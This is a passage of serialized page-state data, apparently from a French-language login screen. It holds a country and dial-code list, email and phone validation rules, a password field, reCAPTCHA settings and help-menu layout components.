                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViVEr_",
                                code: "TJ",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Tadjikistan",
                                },
                                phoneCodePrefix: "992",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViVFf_",
                                code: "TW",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Ta\u00EFwan",
                                },
                                phoneCodePrefix: "886",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViVFr_",
                                code: "TZ",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Tanzanie",
                                },
                                phoneCodePrefix: "255",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViVET_",
                                code: "TD",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Tchad",
                                },
                                phoneCodePrefix: "235",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQ1r_",
                                code: "CZ",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Tch\u00E9quie",
                                },
                                phoneCodePrefix: "420",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViVEb_",
                                code: "TF",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value:
                                    "Terres\x20australes\x20fran\u00E7aises",
                                },
                                phoneCodePrefix: "262",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViSU__",
                                code: "IO",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value:
                                    "Territoire\x20britannique\x20de\x20l\u2019oc\u00E9an\x20Indien",
                                },
                                phoneCodePrefix: "246",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViUFP_",
                                code: "PS",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Territoires\x20palestiniens",
                                },
                                phoneCodePrefix: "970",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViVEj_",
                                code: "TH",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Tha\u00EFlande",
                                },
                                phoneCodePrefix: "66",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViVEz_",
                                code: "TL",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Timor\x20oriental",
                                },
                                phoneCodePrefix: "670",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViVEf_",
                                code: "TG",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Togo",
                                },
                                phoneCodePrefix: "228",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViVEv_",
                                code: "TK",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Tokelau",
                                },
                                phoneCodePrefix: "690",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViVE__",
                                code: "TO",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Tonga",
                                },
                                phoneCodePrefix: "676",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViVFT_",
                                code: "TT",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Trinit\u00E9-et-Tobago",
                                },
                                phoneCodePrefix: "1",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViVE7_",
                                code: "TN",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Tunisie",
                                },
                                phoneCodePrefix: "216",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViVE3_",
                                code: "TM",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Turkm\u00E9nistan",
                                },
                                phoneCodePrefix: "993",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViVFL_",
                                code: "TR",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Turquie",
                                },
                                phoneCodePrefix: "90",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViVFb_",
                                code: "TV",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Tuvalu",
                                },
                                phoneCodePrefix: "688",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViVUH_",
                                code: "UA",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Ukraine",
                                },
                                phoneCodePrefix: "380",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViVVn_",
                                code: "UY",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Uruguay",
                                },
                                phoneCodePrefix: "598",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViVlX_",
                                code: "VU",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Vanuatu",
                                },
                                phoneCodePrefix: "678",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViVkX_",
                                code: "VE",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Venezuela",
                                },
                                phoneCodePrefix: "58",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViVk7_",
                                code: "VN",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Vi\u00EAt\x20Nam",
                                },
                                phoneCodePrefix: "84",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViV0b_",
                                code: "WF",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Wallis-et-Futuna",
                                },
                                phoneCodePrefix: "681",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViWUX_",
                                code: "YE",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Y\u00E9men",
                                },
                                phoneCodePrefix: "967",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViWk3_",
                                code: "ZM",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Zambie",
                                },
                                phoneCodePrefix: "260",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViWlf_",
                                code: "ZW",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Zimbabwe",
                                },
                                phoneCodePrefix: "263",
                              },
                            ],
                            invalidEmailErrorMessage: {
                              __typename: "GrowthLocalizedString",
                              value:
                                "Veuillez\x20saisir\x20une\x20adresse\x20e-mail\x20valide.",
                            },
                            invalidEmailPhoneDefaultErrorMessage: {
                              __typename: "GrowthLocalizedString",
                              value:
                                "Veuillez\x20saisir\x20une\x20adresse\x20e-mail\x20ou\x20un\x20num\u00E9ro\x20de\x20mobile\x20valide.",
                            },
                            invalidPhoneErrorMessage: {
                              __typename: "GrowthLocalizedString",
                              value:
                                "Veuillez\x20saisir\x20un\x20num\u00E9ro\x20de\x20mobile\x20valide",
                            },
                            onEmailFieldChange: null,
                            onPhoneFieldChange: null,
                            placeholder: {
                              __typename: "GrowthLocalizedString",
                              value:
                                "E-mail\x20ou\x20num\u00E9ro\x20de\x20mobile",
                            },
                            emailPhoneInputSize: null,
                            userLoginId: {
                              __typename: "CLCSStringField",
                              initialSensitiveValue: {
                                __typename: "CLCSPlainString",
                                value: "",
                              },
                              initialStringValue: "",
                              shouldEncrypt: null,
                              validations: [
                                {
                                  __typename: "CLCSStringValidation",
                                  check: {
                                    __typename: "CLCSStringValueCheckLength",
                                    checkType: "CLCSStringValueCheckLength",
                                    maxLength: 50,
                                    minLength: 1,
                                  },
                                  errorMessage: {
                                    __typename: "GrowthLocalizedString",
                                    value:
                                      "Veuillez\x20saisir\x20une\x20adresse\x20e-mail\x20ou\x20un\x20num\u00E9ro\x20de\x20t\u00E9l\u00E9phone\x20valide.",
                                  },
                                },
                                {
                                  __typename: "CLCSStringValidation",
                                  check: {
                                    __typename: "CLCSStringValueCheckLength",
                                    checkType: "CLCSStringValueCheckLength",
                                    maxLength: 50,
                                    minLength: 5,
                                  },
                                  errorMessage: {
                                    __typename: "GrowthLocalizedString",
                                    value:
                                      "Veuillez\x20saisir\x20une\x20adresse\x20e-mail\x20ou\x20un\x20num\u00E9ro\x20de\x20t\u00E9l\u00E9phone\x20valide.",
                                  },
                                },
                                {
                                  __typename: "CLCSStringValidation",
                                  check: {
                                    __typename: "CLCSStringValueCheckPattern",
                                    checkType: "CLCSStringValueCheckPattern",
                                    pattern:
                                      "\x5E\\s\x2A\x28\x3F:[\x5E\x40\\s]\x2B\x40[\x5E\x40\\s]\x2B\\.[\x5E\x40\\s]\x2B\x7C[\x2B]\x3F[0-9\x28][0-9\\s\\-\x28\x29.]{6,}\x29\\s\x2A\x24",
                                  },
                                  errorMessage: {
                                    __typename: "GrowthLocalizedString",
                                    value:
                                      "Veuillez\x20saisir\x20une\x20adresse\x20e-mail\x20ou\x20un\x20num\u00E9ro\x20de\x20t\u00E9l\u00E9phone\x20valide.",
                                  },
                                },
                              ],
                              fieldType: "CLCSStringField",
                              id: "userLoginId",
                              persistedCacheKey: null,
                              loggingInputKind: "userLoginId",
                            },
                            loggingViewName: "undefinedCLCSViewNameInput",
                            trackingInfo:
                              '{"clcsSessionId":"0b0512cc-c277-496a-8bcb-077b3b09f7d8","clcsRenditionId":"0ede45bc-1389-4d48-832d-ecfe8e24bf45","hellfireSessionId":"52748767-873b-4fc6-8656-2aad7cc9beaf","requestId":"956bf31d-ad4f-43eb-9f1d-174711763927-69042145"}',
                            validationStatusValid: null,
                          },
                          {
                            __typename: "CLCSPasswordInput",
                            testId: "field-password",
                            componentType: "CLCSPasswordInput",
                            key: "key_21",
                            loggingViewName:
                              "undefinedCLCSViewNamePasswordInput",
                            trackingInfo:
                              '{"clcsSessionId":"0b0512cc-c277-496a-8bcb-077b3b09f7d8","clcsRenditionId":"0ede45bc-1389-4d48-832d-ecfe8e24bf45","hellfireSessionId":"52748767-873b-4fc6-8656-2aad7cc9beaf","requestId":"956bf31d-ad4f-43eb-9f1d-174711763927-69042145"}',
                            eyeIconTitle: {
                              __typename: "GrowthLocalizedString",
                              value: "Afficher\x20le\x20mot\x20de\x20passe",
                            },
                            eyeOffIconTitle: {
                              __typename: "GrowthLocalizedString",
                              value: "Masquer\x20le\x20mot\x20de\x20passe",
                            },
                            isHiddenForPasswordManagerCollection: true,
                            accessibilityDescription: null,
                            field: {
                              __typename: "CLCSStringField",
                              initialSensitiveValue: {
                                __typename: "CLCSPlainString",
                                value: "",
                              },
                              initialStringValue: "",
                              shouldEncrypt: null,
                              validations: [],
                              fieldType: "CLCSStringField",
                              id: "password",
                              persistedCacheKey: null,
                              loggingInputKind: "password",
                            },
                            onChange: null,
                            placeholder: {
                              __typename: "GrowthLocalizedString",
                              value: "Mot\x20de\x20passe",
                            },
                            inputSize: null,
                            validationStatusValid: null,
                          },
                          {
                            __typename: "CLCSVerticalStack",
                            testId: null,
                            componentType: "CLCSVerticalStack",
                            key: "key_22",
                            semanticElement: null,
                            children: [
                              {
                                __typename: "CLCSEmailPhoneInput",
                                componentType: "CLCSEmailPhoneInput",
                                key: "key_20",
                              },
                              {
                                __typename: "CLCSPasswordInput",
                                componentType: "CLCSPasswordInput",
                                key: "key_21",
                              },
                            ],
                            contentJustification: null,
                            contentSpacing: null,
                            contentSpacingSize: null,
                            itemAlignment: null,
                            maxWidth: null,
                            style: null,
                          },
                          {
                            __typename: "CLCSButton",
                            testId: "continue-button",
                            disabledField: null,
                            accessibilityDescription: null,
                            icon: null,
                            iconPosition: null,
                            label: {
                              __typename: "GrowthLocalizedString",
                              value: "Continuer",
                            },
                            onPress: {
                              __typename: "CLCSSequentialEffect",
                              rootKey: "key_23",
                              nodes: [
                                {
                                  __typename: "CLCSRecaptchaExecute",
                                  effectType: "CLCSRecaptchaExecute",
                                  errorHandling: null,
                                  key: "key_11",
                                  config: {
                                    __typename:
                                      "AcquisitionRecaptchaConfiguration",
                                    action: null,
                                    siteKey:
                                      "6Lf8hrcUAAAAAIpQAFW2VFjtiYnThOjZOA5xvLyR",
                                    timeoutMs: 2500,
                                  },
                                  isVersion2: false,
                                  reCaptchaError: {
                                    __typename: "CLCSStringField",
                                    initialSensitiveValue: null,
                                    initialStringValue: null,
                                    shouldEncrypt: null,
                                    validations: [],
                                    fieldType: "CLCSStringField",
                                    id: "recaptchaError",
                                    persistedCacheKey: null,
                                    loggingInputKind: null,
                                  },
                                  reCaptchaResponseTime: {
                                    __typename: "CLCSIntegerField",
                                    initialIntegerValue: null,
                                    fieldType: "CLCSIntegerField",
                                    id: "recaptchaResponseTime",
                                    persistedCacheKey: null,
                                    loggingInputKind: null,
                                  },
                                  reCaptchaResult: {
                                    __typename: "CLCSStringField",
                                    initialSensitiveValue: null,
                                    initialStringValue: null,
                                    shouldEncrypt: null,
                                    validations: [],
                                    fieldType: "CLCSStringField",
                                    id: "recaptchaResponseToken",
                                    persistedCacheKey: null,
                                    loggingInputKind: null,
                                  },
                                },
                                {
                                  __typename: "CLCSDismiss",
                                  effectType: "CLCSDismiss",
                                  errorHandling: null,
                                  key: "key_1",
                                  loggingAction: "Closed",
                                  loggingCommand: "DismissCommand",
                                },
                                {
                                  __typename: "CLCSShowSystemAlert",
                                  effectType: "CLCSShowSystemAlert",
                                  errorHandling: null,
                                  key: "key_2",
                                  loggingAction: null,
                                  loggingCommand: null,
                                },
                                {
                                  __typename: "CLCSRequestScreenUpdate",
                                  effectType: "CLCSRequestScreenUpdate",
                                  errorHandling: {
                                    __typename: "CLCSEffectErrorHandlingAlert",
                                    errorHandlingType:
                                      "CLCSEffectErrorHandlingAlert",
                                    alert: {
                                      __typename: "AlertDialog",
                                      errorCode: null,
                                      message: {
                                        __typename: "GrowthLocalizedString",
                                        value:
                                          "D\u00E9sol\u00E9s,\x20impossible\x20d\x27effectuer\x20cette\x20action\x20pour\x20le\x20moment.\x20Veuillez\x20r\u00E9essayer\x20plus\x20tard.",
                                      },
                                      title: null,
                                    },
                                  },
                                  key: "key_3",
                                  loggingAction: "Submitted",
                                  loggingCommand: "SubmitCommand",
                                  autoLoginToken: null,
                                  inputFieldRequirements: [
                                    {
                                      __typename:
                                        "CLCSActionInputFieldRequirement",
                                      field: {
                                        __typename: "CLCSStringField",
                                        fieldType: "CLCSStringField",
                                        id: "userLoginId",
                                        persistedCacheKey: null,
                                        initialSensitiveValue: {
                                          __typename: "CLCSPlainString",
                                          value: "",
                                        },
                                        initialStringValue: "",
                                        shouldEncrypt: null,
                                        validations: [
                                          {
                                            __typename: "CLCSStringValidation",
                                            check: {
                                              __typename:
                                                "CLCSStringValueCheckLength",
                                              checkType:
                                                "CLCSStringValueCheckLength",
                                              maxLength: 50,
                                              minLength: 1,
                                            },
                                            errorMessage: {
                                              __typename:
                                                "GrowthLocalizedString",
                                              value:
                                                "Veuillez\x20saisir\x20une\x20adresse\x20e-mail\x20ou\x20un\x20num\u00E9ro\x20de\x20t\u00E9l\u00E9phone\x20valide.",
                                            },
                                          },
                                          {
                                            __typename: "CLCSStringValidation",
                                            check: {
                                              __typename:
                                                "CLCSStringValueCheckLength",
                                              checkType:
                                                "CLCSStringValueCheckLength",
                                              maxLength: 50,
                                              minLength: 5,
                                            },
                                            errorMessage: {
                                              __typename:
                                                "GrowthLocalizedString",
                                              value:
                                                "Veuillez\x20saisir\x20une\x20adresse\x20e-mail\x20ou\x20un\x20num\u00E9ro\x20de\x20t\u00E9l\u00E9phone\x20valide.",
                                            },
                                          },
                                          {
                                            __typename: "CLCSStringValidation",
                                            check: {
                                              __typename:
                                                "CLCSStringValueCheckPattern",
                                              checkType:
                                                "CLCSStringValueCheckPattern",
                                              pattern:
                                                "\x5E\\s\x2A\x28\x3F:[\x5E\x40\\s]\x2B\x40[\x5E\x40\\s]\x2B\\.[\x5E\x40\\s]\x2B\x7C[\x2B]\x3F[0-9\x28][0-9\\s\\-\x28\x29.]{6,}\x29\\s\x2A\x24",
                                            },
                                            errorMessage: {
                                              __typename:
                                                "GrowthLocalizedString",
                                              value:
                                                "Veuillez\x20saisir\x20une\x20adresse\x20e-mail\x20ou\x20un\x20num\u00E9ro\x20de\x20t\u00E9l\u00E9phone\x20valide.",
                                            },
                                          },
                                        ],
                                        loggingInputKind: "userLoginId",
                                      },
                                      required: true,
                                    },
                                    {
                                      __typename:
                                        "CLCSActionInputFieldRequirement",
                                      field: {
                                        __typename: "CLCSStringField",
                                        fieldType: "CLCSStringField",
                                        id: "countryCode",
                                        persistedCacheKey: null,
                                        initialSensitiveValue: {
                                          __typename: "CLCSPlainString",
                                          value: "33",
                                        },
                                        initialStringValue: "33",
                                        shouldEncrypt: null,
                                        validations: [],
                                        loggingInputKind: "countryCode",
                                      },
                                      required: true,
                                    },
                                    {
                                      __typename:
                                        "CLCSActionInputFieldRequirement",
                                      field: {
                                        __typename: "CLCSStringField",
                                        fieldType: "CLCSStringField",
                                        id: "countryIsoCode",
                                        persistedCacheKey: null,
                                        initialSensitiveValue: {
                                          __typename: "CLCSPlainString",
                                          value: "FR",
                                        },
                                        initialStringValue: "FR",
                                        shouldEncrypt: null,
                                        validations: [],
                                        loggingInputKind: "countryIsoCode",
                                      },
                                      required: true,
                                    },
                                    {
                                      __typename:
                                        "CLCSActionInputFieldRequirement",
                                      field: {
                                        __typename: "CLCSStringField",
                                        fieldType: "CLCSStringField",
                                        id: "password",
                                        persistedCacheKey: null,
                                        initialSensitiveValue: {
                                          __typename: "CLCSPlainString",
                                          value: "",
                                        },
                                        initialStringValue: "",
                                        shouldEncrypt: null,
                                        validations: [],
                                        loggingInputKind: "password",
                                      },
                                      required: false,
                                    },
                                    {
                                      __typename:
                                        "CLCSActionInputFieldRequirement",
                                      field: {
                                        __typename: "CLCSStringField",
                                        fieldType: "CLCSStringField",
                                        id: "recaptchaError",
                                        persistedCacheKey: null,
                                        initialSensitiveValue: {
                                          __typename: "CLCSPlainString",
                                          value: "",
                                        },
                                        initialStringValue: "",
                                        shouldEncrypt: null,
                                        validations: [],
                                        loggingInputKind: "recaptchaError",
                                      },
                                      required: false,
                                    },
                                    {
                                      __typename:
                                        "CLCSActionInputFieldRequirement",
                                      field: {
                                        __typename: "CLCSIntegerField",
                                        fieldType: "CLCSIntegerField",
                                        id: "recaptchaResponseTime",
                                        persistedCacheKey: null,
                                        initialIntegerValue: null,
                                        loggingInputKind:
                                          "recaptchaResponseTime",
                                      },
                                      required: false,
                                    },
                                    {
                                      __typename:
                                        "CLCSActionInputFieldRequirement",
                                      field: {
                                        __typename: "CLCSStringField",
                                        fieldType: "CLCSStringField",
                                        id: "recaptchaResponseToken",
                                        persistedCacheKey: null,
                                        initialSensitiveValue: {
                                          __typename: "CLCSPlainString",
                                          value: "",
                                        },
                                        initialStringValue: "",
                                        shouldEncrypt: null,
                                        validations: [],
                                        loggingInputKind:
                                          "recaptchaResponseToken",
                                      },
                                      required: false,
                                    },
                                  ],
                                  preload: null,
                                  serverScreenUpdate:
                                    '{"realm":"custom","name":"growthProcessLogin","metadata":{"recaptchaSiteKey":"6Lf8hrcUAAAAAIpQAFW2VFjtiYnThOjZOA5xvLyR"},"loggingAction":"Submitted","loggingCommand":"SubmitCommand","referrerRenditionId":"0ede45bc-1389-4d48-832d-ecfe8e24bf45"}',
                                },
                                {
                                  __typename: "CLCSSequentialEffect",
                                  effectType: "CLCSSequentialEffect",
                                  errorHandling: null,
                                  key: "key_23",
                                  effects: [
                                    {
                                      __typename: "CLCSRecaptchaExecute",
                                      key: "key_11",
                                    },
                                    {
                                      __typename: "CLCSRequestScreenUpdate",
                                      key: "key_3",
                                    },
                                  ],
                                },
                              ],
                            },
                            semanticType: "SUBMIT",
                            buttonSize: "LARGE",
                            buttonType: "BRAND",
                            visibilityThreshold: null,
                            componentType: "CLCSButton",
                            key: "key_24",
                            loggingViewName: "continueButton",
                            trackingInfo:
                              '{"clcsSessionId":"0b0512cc-c277-496a-8bcb-077b3b09f7d8","clcsRenditionId":"0ede45bc-1389-4d48-832d-ecfe8e24bf45","hellfireSessionId":"52748767-873b-4fc6-8656-2aad7cc9beaf","requestId":"956bf31d-ad4f-43eb-9f1d-174711763927-69042145"}',
                          },
                          {
                            __typename: "CLCSVerticalStack",
                            testId: null,
                            componentType: "CLCSVerticalStack",
                            key: "key_25",
                            semanticElement: null,
                            children: [
                              {
                                __typename: "CLCSVerticalStack",
                                componentType: "CLCSVerticalStack",
                                key: "key_22",
                              },
                              {
                                __typename: "CLCSButton",
                                componentType: "CLCSButton",
                                key: "key_24",
                              },
                            ],
                            contentJustification: null,
                            contentSpacing: null,
                            contentSpacingSize: {
                              __typename: "CLCSDesignSpaceSize",
                              token: "space-12",
                            },
                            itemAlignment: "STRETCH",
                            maxWidth: null,
                            style: null,
                          },
                          {
                            __typename: "CLCSText",
                            testId: null,
                            componentType: "CLCSText",
                            key: "key_27",
                            loggingViewName: null,
                            trackingInfo: null,
                            overflowWrap: null,
                            plainContent: {
                              __typename: "GrowthLocalizedString",
                              value: "Obtenir\x20de\x20l\x27aide",
                            },
                            richContent: null,
                            textLinkType: null,
                            accessibilityDescription: null,
                            alignment: null,
                            alignmentResponsive: null,
                            color: null,
                            linkEffects: null,
                            textSemanticElement: null,
                            typography: {
                              __typename: "CLCSDesignTypography",
                              token: "body",
                            },
                            typographyResponsive: null,
                            visibilityThreshold: null,
                          },
                          {
                            __typename: "CLCSIcon",
                            testId: null,
                            componentType: "CLCSIcon",
                            key: "key_28",
                            color: {
                              __typename: "CLCSDesignColor",
                              token: "foreground",
                            },
                            icon: {
                              __typename: "CLCSDesignIcon",
                              mirrorInRtl: false,
                              svg: '\x3Csvg\x20xmlns\x3D"http:\x2F\x2Fwww.w3.org\x2F2000\x2Fsvg"\x20width\x3D"16"\x20height\x3D"16"\x20fill\x3D"none"\x20viewBox\x3D"0\x200\x2016\x2016"\x3E\x3Cpath\x20fill\x3D"\x23000"\x20fill-rule\x3D"evenodd"\x20d\x3D"m7.999\x2010.437\x205.468-5.468\x201.06\x201.06-5.998\x206a.75.75\x200\x200\x201-1.06\x200l-6-6L2.53\x204.97z"\x20clip-rule\x3D"evenodd"\x2F\x3E\x3C\x2Fsvg\x3E',
                              token: "chevron-down",
                            },
                            iconSize: "SMALL",
                            accessibilityDescription: null,
                          },
                          {
                            __typename: "CLCSHorizontalStack",
                            testId: null,
                            componentType: "CLCSHorizontalStack",
                            key: "key_29",
                            semanticElement: null,
                            children: [
                              {
                                __typename: "CLCSText",
                                componentType: "CLCSText",
                                key: "key_27",
                              },
                              {
                                __typename: "CLCSIcon",
                                componentType: "CLCSIcon",
                                key: "key_28",
                              },
                            ],
                            contentJustification: null,
                            contentSpacing: null,
                            contentSpacingSize: {
                              __typename: "CLCSDesignSpaceSize",
                              token: "space-4",
                            },
                            itemAlignment: "CENTER",
                            maxWidth: null,
                            style: null,
                          },
                          {
                            __typename: "CLCSButtonLink",
                            testId: "help-menu-toggle-expanded",
                            linkAppearance: null,
                            content: {
                              __typename: "CLCSHorizontalStack",
                              componentType: "CLCSHorizontalStack",
                              key: "key_29",
                            },
                            contentLoading: null,
                            onPress: {
                              __typename: "CLCSSetField",
                              rootKey: "key_26",
                              nodes: [
                                {
                                  __typename: "CLCSSetField",
                                  effectType: "CLCSSetField",
                                  errorHandling: null,
                                  key: "key_26",
                                  booleanValue: true,
                                  field: {
                                    __typename: "CLCSBooleanField",
                                    errorMessage: null,
                                    initialBooleanValue: false,
                                    mustBeTrue: null,
                                    fieldType: "CLCSBooleanField",
                                    id: "getHelpExpanded",
                                    persistedCacheKey: null,
                                    loggingInputKind: null,
                                  },
                                  intValue: null,
                                  stringValue: null,
                                },
                              ],
                            },
                            semanticType: null,
                            accessibilityDescription: null,
                            loggingViewName: "undefinedCLCSViewNameButtonLink",
                            trackingInfo:
                              '{"clcsSessionId":"0b0512cc-c277-496a-8bcb-077b3b09f7d8","clcsRenditionId":"0ede45bc-1389-4d48-832d-ecfe8e24bf45","hellfireSessionId":"52748767-873b-4fc6-8656-2aad7cc9beaf","requestId":"956bf31d-ad4f-43eb-9f1d-174711763927-69042145"}',
                            componentType: "CLCSButtonLink",
                            key: "key_30",
                          },
                          {
                            __typename: "CLCSText",
                            testId: null,
                            componentType: "CLCSText",
                            key: "key_32",
                            loggingViewName: null,
                            trackingInfo: null,
                            overflowWrap: null,
                            plainContent: {
                              __typename: "GrowthLocalizedString",
                              value: "Obtenir\x20de\x20l\x27aide",
                            },
                            richContent: null,
                            textLinkType: null,
                            accessibilityDescription: null,
                            alignment: null,
                            alignmentResponsive: null,
                            color: null,
                            linkEffects: null,
                            textSemanticElement: null,
                            typography: {
                              __typename: "CLCSDesignTypography",
                              token: "body",
                            },
                            typographyResponsive: null,
                            visibilityThreshold: null,
                          },
                          {
                            __typename: "CLCSIcon",
                            testId: null,
                            componentType: "CLCSIcon",
                            key: "key_33",
                            color: {
                              __typename: "CLCSDesignColor",
                              token: "foreground",
                            },
                            icon: {
                              __typename: "CLCSDesignIcon",
                              mirrorInRtl: false,
                              svg: '\x3Csvg\x20xmlns\x3D"http:\x2F\x2Fwww.w3.org\x2F2000\x2Fsvg"\x20width\x3D"16"\x20height\x3D"16"\x20fill\x3D"none"\x20viewBox\x3D"0\x200\x2016\x2016"\x3E\x3Cpath\x20fill\x3D"\x23000"\x20fill-rule\x3D"evenodd"\x20d\x3D"m7.999\x205.563\x205.468\x205.468\x201.06-1.06-5.998-6a.75.75\x200\x200\x200-1.06\x200l-6\x206\x201.061\x201.06z"\x20clip-rule\x3D"evenodd"\x2F\x3E\x3C\x2Fsvg\x3E',
                              token: "chevron-up",
                            },
                            iconSize: "SMALL",
                            accessibilityDescription: null,
                          },
                          {
                            __typename: "CLCSHorizontalStack",
                            testId: null,
                            componentType: "CLCSHorizontalStack",
                            key: "key_34",
                            semanticElement: null,
                            children: [
                              {
                                __typename: "CLCSText",
                                componentType: "CLCSText",
                                key: "key_32",
                              },
                              {
                                __typename: "CLCSIcon",
                                componentType: "CLCSIcon",
                                key: "key_33",
                              },
                            ],
                            contentJustification: null,
                            contentSpacing: null,
                            contentSpacingSize: {
                              __typename: "CLCSDesignSpaceSize",
                              token: "space-4",
                            },
                            itemAlignment: "CENTER",
                            maxWidth: null,
                            style: null,
                          },
                          {
                            __typename: "CLCSButtonLink",
                            testId: "help-menu-toggle-collapsed",
                            linkAppearance: null,
                            content: {
                              __typename: "CLCSHorizontalStack",
                              componentType: "CLCSHorizontalStack",
                              key: "key_34",
                            },
                            contentLoading: null,
                            onPress: {
                              __typename: "CLCSSetField",
                              rootKey: "key_31",
                              nodes: [
                                {
                                  __typename: "CLCSSetField",
                                  effectType: "CLCSSetField",
                                  errorHandling: null,
                                  key: "key_31",
                                  booleanValue: false,
                                  field: {
                                    __typename: "CLCSBooleanField",
                                    errorMessage: null,
                                    initialBooleanValue: false,
                                    mustBeTrue: null,
                                    fieldType: "CLCSBooleanField",
                                    id: "getHelpExpanded",
                                    persistedCacheKey: null,
                                    loggingInputKind: null,
                                  },
                                  intValue: null,
                                  stringValue: null,
                                },
                              ],
                            },
                            semanticType: null,
                            accessibilityDescription: null,
                            loggingViewName: "undefinedCLCSViewNameButtonLink",
                            trackingInfo:
                              '{"clcsSessionId":"0b0512cc-c277-496a-8bcb-077b3b09f7d8","clcsRenditionId":"0ede45bc-1389-4d48-832d-ecfe8e24bf45","hellfireSessionId":"52748767-873b-4fc6-8656-2aad7cc9beaf","requestId":"956bf31d-ad4f-43eb-9f1d-174711763927-69042145"}',
                            componentType: "CLCSButtonLink",
                            key: "key_35",
                          },
                          {
                            __typename: "CLCSFieldDependentContent",
                            testId: null,
                            componentType: "CLCSFieldDependentContent",
                            key: "key_36",
                            defaultContent: null,
                            contentField: {
                              __typename: "CLCSBooleanField",
                              errorMessage: null,
                              initialBooleanValue: false,
                              mustBeTrue: null,
                              fieldType: "CLCSBooleanField",
                              id: "getHelpExpanded",
                              persistedCacheKey: null,
                              loggingInputKind: null,
                            },
                            matchers: [
                              {
                                __typename: "CLCSFieldDependentContentMatcher",
                                check: {
                                  __typename:
                                    "CLCSFieldDependentContentMatcherCheck",
                                  isBooleanEqual: {
                                    __typename:
                                      "CLCSFieldDependentContentMatcherCheckIsBooleanEqual",
                                    value: false,
                                  },
                                  isStringEqual: null,
                                },
                                content: {
                                  __typename: "CLCSButtonLink",
                                  componentType: "CLCSButtonLink",
                                  key: "key_30",
                                },
                              },
                              {
                                __typename: "CLCSFieldDependentContentMatcher",
                                check: {
                                  __typename:
                                    "CLCSFieldDependentContentMatcherCheck",
                                  isBooleanEqual: {
                                    __typename:
